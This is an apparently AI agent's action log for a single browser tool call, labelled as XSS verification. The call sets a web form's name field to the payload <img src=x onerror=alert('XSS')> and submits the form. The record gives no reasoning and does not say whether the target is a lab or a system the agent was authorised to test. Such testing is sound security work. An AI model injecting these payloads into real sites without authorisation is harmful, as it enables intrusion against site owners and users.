# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"use_browser","directly_call_tool_params":{"js":"(function(){var i=document.querySelector('input[name=name]'); if(!i) return JSON.stringify({error:'no input'}); i.value=\"\u003cimg src=x onerror=alert('XSS')\u003e\"; document.querySelector('form.box-form').submit(); return JSON.stringify({submitted:true, value:i.value});})()","op":"eval","session":"xss-verify","timeout":25},"identifier":"browser_submit_form_payload"}
```

